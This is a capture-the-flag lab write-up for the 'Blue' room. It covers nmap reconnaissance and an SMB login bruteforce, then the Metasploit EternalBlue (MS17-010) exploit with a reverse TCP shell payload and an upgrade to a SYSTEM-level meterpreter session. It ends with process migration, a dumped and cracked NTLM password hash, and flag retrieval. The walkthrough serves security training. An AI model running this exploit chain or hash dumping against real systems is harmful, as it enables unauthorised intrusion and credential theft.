# Blue 


## Task 1: Recon 


#### Q:  Scan the machine. 
A: used Nmap scan below 

```bash 
nmap -sC -sV -O -p- -vvv -oN scanresults.nmap 10.66.164.96
#...
Initiating Ping Scan at 18:51
Scanning 10.66.164.96 [4 ports]
#...
Initiating Parallel DNS resolution of 1 host. at 18:51
#...
Initiating SYN Stealth Scan at 18:51
Scanning ip-10-66-164-96.ec2.internal (10.66.164.96) [65535 ports]
Discovered open port 3389/tcp on 10.66.164.96
Discovered open port 135/tcp on 10.66.164.96
Discovered open port 445/tcp on 10.66.164.96
Discovered open port 139/tcp on 10.66.164.96
Increasing send delay for 10.66.164.96 from 0 to 5 due to 32 out of 106 dropped probes since last increase.
Increasing send delay for 10.66.164.96 from 5 to 10 due to 11 out of 29 dropped probes since last increase.
Increasing send delay for 10.66.164.96 from 10 to 20 due to 11 out of 11 dropped probes since last increase.
SYN Stealth Scan Timing: About 2.50% done; ETC: 19:12 (0:20:07 remaining)
SYN Stealth Scan Timing: About 2.50% done; ETC: 19:12 (0:20:07 remaining)
Discovered open port 49153/tcp on 10.66.164.96
SYN Stealth Scan Timing: About 8.76% done; ETC: 19:15 (0:21:31 remaining)
#...

```

#### Q: How many ports are open with a port number under 1000?
A: 3


#### Q: How many ports are open with a port number under 1000?
A: 3

#### Q: What is this machine vulnerable to? (Answer in the form of: ms??-???, ex: ms08-067)
A: MS17-010




## Task 2: Gain Access 


#### Q: Find the exploitation code we will run against the machine. What is the full path of the code? (Ex: exploit/........)
A: exploit/windows/smb/ms17_010_eternalblue


<!--  auxiliary/scanner/smb/smb_ms17_010   auxiliary/admin/smb/ms17_010_command   auxiliary/scanner/smb/smb_login -->
```bash 
msfconsole  
msf > search auxiliary smb

Matching Modules
================

   #   Full Name                                                                 Disclosure Date  Rank    Check  Name
   -   ---------                                                                 ---------------  ----    -----  ----
   0   auxiliary/server/capture/smb                                              .                normal  No     Authentication Capture: SMB
   #... 
   13  auxiliary/admin/smb/ms17_010_command                                      2017-03-14       normal  No     MS17-010 EternalRomance/EternalSynergy/EternalChampion SMB Remote Windows Command Execution
   14    \_ AKA: ETERNALSYNERGY                                                  .                .       .      .
   15    \_ AKA: ETERNALROMANCE                                                  .                .       .      .
   16    \_ AKA: ETERNALCHAMPION                                                 .                .       .      .
   17    \_ AKA: ETERNALBLUE                                                     .                .       .      .
   18  auxiliary/scanner/smb/smb_ms17_010                                        .                normal  Yes    MS17-010 SMB RCE Detection
   19    \_ AKA: DOUBLEPULSAR                                                    .                .       .      .
   20    \_ AKA: ETERNALBLUE                                                     .                .       .      .
   #...
   61  auxiliary/scanner/smb/smb_login                                           .                normal  No     SMB Login Check Scanner
  #... 

msf > use auxiliary/scanner/smb/smb_login
[*] New in Metasploit 6.4 - The CreateSession option within this module can open an interactive session
msf auxiliary(scanner/smb/smb_login) > show options
#...
   RHOSTS                              yes       The target host(s), see https://docs.metasploit.com/docs/using-metasp
                                                 loit/basics/using-metasploit.html
   RPORT              445              yes       The SMB service port (TCP)
#...
msf auxiliary(scanner/smb/smb_login) > set RHOSTS 10.66.164.96
RHOSTS => 10.66.164.96
msf auxiliary(scanner/smb/smb_login) > run
[*] 10.66.164.96:445      - Starting SMB login bruteforce
[*] 10.66.164.96:445      - Error: 10.66.164.96: Metasploit::Framework::LoginScanner::Invalid Cred details can't be blank, Cred details can't be blank (Metasploit::Framework::LoginScanner::SMB)
[*] 10.66.164.96:445      - Scanned 1 of 1 hosts (100% complete)
[*] 10.66.164.96:445      - Bruteforce completed, 0 credentials were successful.
[*] 10.66.164.96:445      - You can open an SMB session with these credentials and CreateSession set to true
[*] Auxiliary module execution completed
msf auxiliary(scanner/smb/smb_login) > set ANONYMOUS_LOGIN true 
ANONYMOUS_LOGIN => true
msf auxiliary(scanner/smb/smb_login) > set BLANK_PASSWORDS true
BLANK_PASSWORDS => true
msf auxiliary(scanner/smb/smb_login) > set CREATESESSION true
CREATESESSION => true
msf auxiliary(scanner/smb/smb_login) > run
[*] 10.66.164.96:445      - Starting SMB login bruteforce
[-] 10.66.164.96:445      - Could not connect
[*] 10.66.164.96:445      - Scanned 1 of 1 hosts (100% complete)
[*] 10.66.164.96:445      - Bruteforce completed, 0 credentials were successful.
[*] 10.66.164.96:445      - 0 SMB sessions were opened successfully.
[*] Auxiliary module execution completed

msf auxiliary(scanner/smb/smb_login) > back 
msf search ms17 

Matching Modules
================

   #   Full Name                                             Disclosure Date  Rank     Check  Name
   -   ---------                                             ---------------  ----     -----  ----
   0   exploit/windows/smb/ms17_010_eternalblue              2017-03-14       average  Yes    MS17-010 EternalBlue SMB Remote Windows Kernel Pool Corruption
   1     \_ target: Automatic Target                         .                .        .      .
   2     \_ target: Windows 7                                .                .        .      .
   3     \_ target: Windows Embedded Standard 7              .                .        .      .
   4     \_ target: Windows Server 2008 R2                   .                .        .      .
   5     \_ target: Windows 8                                .                .        .      .
   6     \_ target: Windows 8.1                              .                .        .      .
   7     \_ target: Windows Server 2012                      .                .        .      .
   8     \_ target: Windows 10 Pro                           .                .        .      .
   9     \_ target: Windows 10 Enterprise Evaluation         .                .        .      .
   10  exploit/windows/smb/ms17_010_psexec                   2017-03-14       normal   Yes    MS17-010 EternalRomance/EternalSynergy/EternalChampion SMB Remote Windows Code Execution
   11    \_ target: Automatic                                .                .        .      .
   12    \_ target: PowerShell                               .                .        .      .
   13    \_ target: Native upload                            .                .        .      .
   14    \_ target: MOF upload                               .                .        .      .
   15    \_ AKA: ETERNALSYNERGY                              .                .        .      .
   16    \_ AKA: ETERNALROMANCE                              .                .        .      .
   17    \_ AKA: ETERNALCHAMPION                             .                .        .      .
   18    \_ AKA: ETERNALBLUE                                 .                .        .      .
   19  auxiliary/admin/smb/ms17_010_command                  2017-03-14       normal   No     MS17-010 EternalRomance/EternalSynergy/EternalChampion SMB Remote Windows Command Execution
   20    \_ AKA: ETERNALSYNERGY                              .                .        .      .
   21    \_ AKA: ETERNALROMANCE                              .                .        .      .
   22    \_ AKA: ETERNALCHAMPION                             .                .        .      .
   23    \_ AKA: ETERNALBLUE                                         .                .        .      .
   24  auxiliary/scanner/smb/smb_ms17_010                    .                normal   Yes    MS17-010 SMB RCE Detection
   25    \_ AKA: DOUBLEPULSAR                                .                .        .      .
   26    \_ AKA: ETERNALBLUE                                 .                .        .      .
#... 
```

#### Q: Show options and set the one required value. What is the name of this value? (All caps for submission)
A: RHOSTS
<br/>



#### Q: Usually it would be fine to run this exploit as is; however, for the sake of learning, you should do one more thing before exploiting the target. Enter the following command and press enter: "set payload windows/x64/shell/reverse_tcp". With that done, run the exploit! 
A: done

```bash 
msf > use windows/smb/ms17_010_eternalblue
msf exploit(windows/smb/ms17_010_eternalblue) > set RHOSTS 10.66.160.78
RHOSTS => 10.66.160.78
msf exploit(windows/smb/ms17_010_eternalblue) > set payload windows/x64/shell/reverse_tcp
payload => windows/x64/shell/reverse_tcp
msf exploit(windows/smb/ms17_010_eternalblue) > run
[*] Started reverse TCP handler on 10.66.115.71:4444 
[*] 10.66.160.78:445 - Using auxiliary/scanner/smb/smb_ms17_010 as check
[+] 10.66.160.78:445      - Host is likely VULNERABLE to MS17-010! - Windows Server 2012 R2 Datacenter 9600 x64 (64-bit)
/opt/metasploit-framework/embedded/lib/ruby/gems/3.4.0/gems/recog-3.1.37/lib/recog/fingerprint/regexp_factory.rb:34: warning: nested repeat operator '+' and '?' was replaced with '*' in regular expression
[*] 10.66.160.78:445      - Scanned 1 of 1 hosts (100% complete)
[+] 10.66.160.78:445 - The target is vulnerable.
[*] 10.66.160.78:445 - shellcode size: 1283
[*] 10.66.160.78:445 - numGroomConn: 12
[*] 10.66.160.78:445 - Target OS: Windows Server 2012 R2 Datacenter 9600
[+] 10.66.160.78:445 - got good NT Trans response
[+] 10.66.160.78:445 - got good NT Trans response
[+] 10.66.160.78:445 - SMB1 session setup allocate nonpaged pool success
[+] 10.66.160.78:445 - SMB1 session setup allocate nonpaged pool success
[+] 10.66.160.78:445 - good response status for nx: INVALID_PARAMETER
[+] 10.66.160.78:445 - good response status for nx: INVALID_PARAMETER
[*] Sending stage (336 bytes) to 10.66.160.78
[*] Command shell session 1 opened (10.66.115.71:4444 -> 10.66.160.78:49231) at 2026-12-02 20:08:27 +0000


Shell Banner:
Microsoft Windows [Version 6.3.9600]
-----
          

C:\Windows\system32>whoami
whoami
nt authority\system

C:\Windows\system32>
```
<br/>



## Task 3: Escalate 

#### Q: If you haven't already, background the previously gained shell (CTRL + Z). Research online how to convert a shell to meterpreter shell in metasploit. What is the name of the post module we will use? (Exact path, similar to the exploit we previously selected) 
A: post/multi/manage/shell_to_meterpreter

```bash
msf > use windows/smb/ms17_010_eternalblue
msf exploit(windows/smb/ms17_010_eternalblue) > set RHOSTS 10.66.132.2
RHOSTS => 10.66.132.2
msf exploit(windows/smb/ms17_010_eternalblue) > set payload windows/x64/shell/reverse_tcp
payload => windows/x64/shell/reverse_tcp
msf exploit(windows/smb/ms17_010_eternalblue) > run
[*] Started reverse TCP handler on 10.66.115.71:4444 
[*] 10.66.132.2:445 - Using auxiliary/scanner/smb/smb_ms17_010 as check
[+] 10.66.132.2:445       - Host is likely VULNERABLE to MS17-010! - Windows Server 2012 R2 Datacenter 9600 x64 (64-bit)
[*] 10.66.132.2:445       - Scanned 1 of 1 hosts (100% complete)
[+] 10.66.132.2:445 - The target is vulnerable.
[*] 10.66.132.2:445 - shellcode size: 1283
[*] 10.66.132.2:445 - numGroomConn: 12
[*] 10.66.132.2:445 - Target OS: Windows Server 2012 R2 Datacenter 9600
[+] 10.66.132.2:445 - got good NT Trans response
[+] 10.66.132.2:445 - got good NT Trans response
[+] 10.66.132.2:445 - SMB1 session setup allocate nonpaged pool success
[+] 10.66.132.2:445 - SMB1 session setup allocate nonpaged pool success
[+] 10.66.132.2:445 - good response status for nx: INVALID_PARAMETER
[+] 10.66.132.2:445 - good response status for nx: INVALID_PARAMETER
[*] Sending stage (336 bytes) to 10.66.132.2
[*] Command shell session 2 opened (10.66.115.71:4444 -> 10.66.132.2:49230) at 2026-12-03 02:52:41 +0000


Shell Banner:
Microsoft Windows [Version 6.3.9600]
-----
          
C:\Windows\system32>whoami
whoami
nt authority\system

C:\Windows\system32>^Z
Background session 2? [y/N]  y

msf exploit(windows/smb/ms17_010_eternalblue) > sessions -l

Active sessions
===============

  Id  Name  Type               Information                                 Connection
  --  ----  ----               -----------                                 ----------
  2         shell x64/windows  Shell Banner: Microsoft Windows [Version 6  10.66.115.71:4444 -> 10.66.132.2:49230 (10.
                               .3.9600] -----                              66.132.2)

msf exploit(windows/smb/ms17_010_eternalblue) > use post/multi/manage/shell_to_meterpreter
msf post(multi/manage/shell_to_meterpreter) > show options
#...
msf post(multi/manage/shell_to_meterpreter) > set LHOST 10.66.115.71
LHOST => 10.66.115.71
msf post(multi/manage/shell_to_meterpreter) > set SESSION 2
SESSION => 2
msf post(multi/manage/shell_to_meterpreter) > run
[*] Upgrading session ID: 2
[*] Starting exploit/multi/handler
[*] Started reverse TCP handler on 10.66.115.71:4433 
[*] Post module execution completed
msf post(multi/manage/shell_to_meterpreter) > 
[*] Stopping exploit/multi/handler

msf post(multi/manage/shell_to_meterpreter) > sessions -l

Active sessions
===============

  Id  Name  Type               Information                                 Connection
  --  ----  ----               -----------                                 ----------
  2         shell x64/windows  Shell Banner: Microsoft Windows [Version 6  10.66.115.71:4444 -> 10.66.132.2:49230 (10.
                               .3.9600] -----                              66.132.2)

msf post(multi/manage/shell_to_meterpreter) > sessions -i 2
#...
msf post(multi/manage/shell_to_meterpreter) > show options 
msf post(multi/manage/shell_to_meterpreter) > run
[*] Upgrading session ID: 2
[*] Starting exploit/multi/handler
[*] Started reverse TCP handler on 10.66.115.71:4433 
[*] Post module execution completed
msf post(multi/manage/shell_to_meterpreter) > 
[*] Sending stage (262332 bytes) to 10.66.132.2
[*] Meterpreter session 3 opened (10.66.115.71:4433 -> 10.66.132.2:49347) at 2026-12-03 03:18:16 +0000
[*] Stopping exploit/multi/handler

msf post(multi/manage/shell_to_meterpreter) > sessions -l

Active sessions
===============

  Id  Name  Type                     Information                              Connection
  --  ----  ----                     -----------                              ----------
  2         shell x64/windows        Shell Banner: Microsoft Windows [Versio  10.66.115.71:4444 -> 10.66.132.2:49230 (
                                     n 6.3.9600] -----                        10.66.132.2)
  3         meterpreter x64/windows  NT AUTHORITY\SYSTEM @ WIN-JO6REVNMMMP    10.66.115.71:4433 -> 10.66.132.2:49347 (
                                                                              10.66.132.2)
```

Verify that we have escalated to NT AUTHORITY\SYSTEM. Run getsystem to confirm this. Feel free to open a dos shell via the command 'shell' and run 'whoami'. 
```bash 
msf post(multi/manage/shell_to_meterpreter) > sessions -i 3
[*] Starting interaction with 3...

meterpreter > ls 
#...
040777/rwxrwxrwx  4096      dir   2014-03-21 19:08:19 +0000  zh-TW
100666/rw-rw-rw-  432640    fil   2014-03-21 18:50:01 +0000  zipfldr.dll

meterpreter > shell
Process 2700 created.
Channel 1 created.
Microsoft Windows [Version 6.3.9600]
(c) 2013 Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
whoami
nt authority\system

C:\Windows\system32>
C:\Windows\system32>^Z
Background channel 1? [y/N]  y
meterpreter > 
```

List all of the processes running via the 'ps' command. 

```bash 
meterpreter > ps

Process List
============

 PID   PPID  Name                 Arch  Session  User                          Path
 ---   ----  ----                 ----  -------  ----                          ----
 0     0     [System Process]
 4     0     System               x64   0
 #...
 496   404   lsass.exe            x64   0        NT AUTHORITY\SYSTEM           C:\Windows\system32\lsass.exe
 #...
 1628  2388  powershell.exe       x64   0        NT AUTHORITY\SYSTEM           C:\Windows\System32\WindowsPowerShell\v
                                                                               1.0\powershell.exe
 #...
 2600  588   cmd.exe              x64   0        NT AUTHORITY\SYSTEM           C:\Windows\System32\cmd.exe
 2700  1628  cmd.exe              x64   0        NT AUTHORITY\SYSTEM           C:\Windows\system32\cmd.exe

meterpreter > 
```
Migrate to this process using the 'migrate PROCESS_ID' command where the process id is the one you just wrote down in the previous step. This may take several attempts, migrating processes is not very stable. If this fails, you may need to re-run the conversion process or reboot the machine and start once again. If this happens, try a different process next time. 

```bash 
meterpreter > migrate 1628
[-] Process already running at PID 1628
meterpreter > migrate 2600
[*] Migrating from 1628 to 2600...
[*] Migration completed successfully.
meterpreter >
```
<br />


## Task 4: Cracking  

#### Q: Within our elevated meterpreter shell, run the command 'hashdump'. This will dump all of the passwords on the machine as long as we have the correct privileges to do so. What is the name of the non-default user? 
A: Jon

```bash 
meterpreter > hashdump
Administrator:500:aad3b435b51404eeaad3b435b51404ee:f311****************************:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6****************************:::
Jon:1002:aad3b435b51404eeaad3b435b51404ee:ffb4****************************:::
meterpreter > 
```

#### Q: Copy this password hash to a file and research how to crack it. What is the cracked password?
A: al******

```bash 
echo "ffb4****************************" > jon_hash.txt 
#could also run: hashcat -m {NTLM} -a 0 {wordlist} jon_hash.txt
#or john 
```
The rainbow table at CrackStation.net got Jon's pw hash returned in a few seconds: al******
<br />




## Task 5: Find flags! 

#### Q: Flag1? This flag can be found at the system root. 
A: flag{a*****_***_*******}

```bash 
#... already with escalated priveleges on the Windows target Lab Machhine, migrated to PID 2600 (cmd.exe) - see above
meterpreter > search -h
#...
meterpreter > search -f *flag*.txt

Found 3 results...
==================

Path                                  Size (bytes)  Modified (UTC)
----                                  ------------  --------------
c:\Users\Jon\Documents\flag3.txt      37            2026-07-31 20:29:31 +0000
c:\Windows\System32\config\flag2.txt  34            2026-07-31 20:26:04 +0000
c:\flag1.txt                          24            2026-07-31 20:24:49 +0000

meterpreter > cat "C:\flag1.txt"
flag{a*****_***_*******}
```


#### Q: *Errata: Windows really doesn't like the location of this flag and can occasionally delete it. It may be necessary in some cases to terminate/restart the machine and rerun the exploit to find this flag. This relatively rare, however, it can happen. 
A: flag{sam********_********_******} 

```bash 
meterpreter > cat "c:\Windows\System32\config\flag2.txt"
flag{sam********_********_******} 
```


#### Q: flag3? This flag can be found in an excellent location to loot. After all, Administrators usually have pretty interesting things saved. 
A: flag{ad***_*********_***_**_********}

```bash 
meterpreter > cat "c:\Users\Jon\Documents\flag3.txt"
flag{ad***_*********_***_**_********}
```
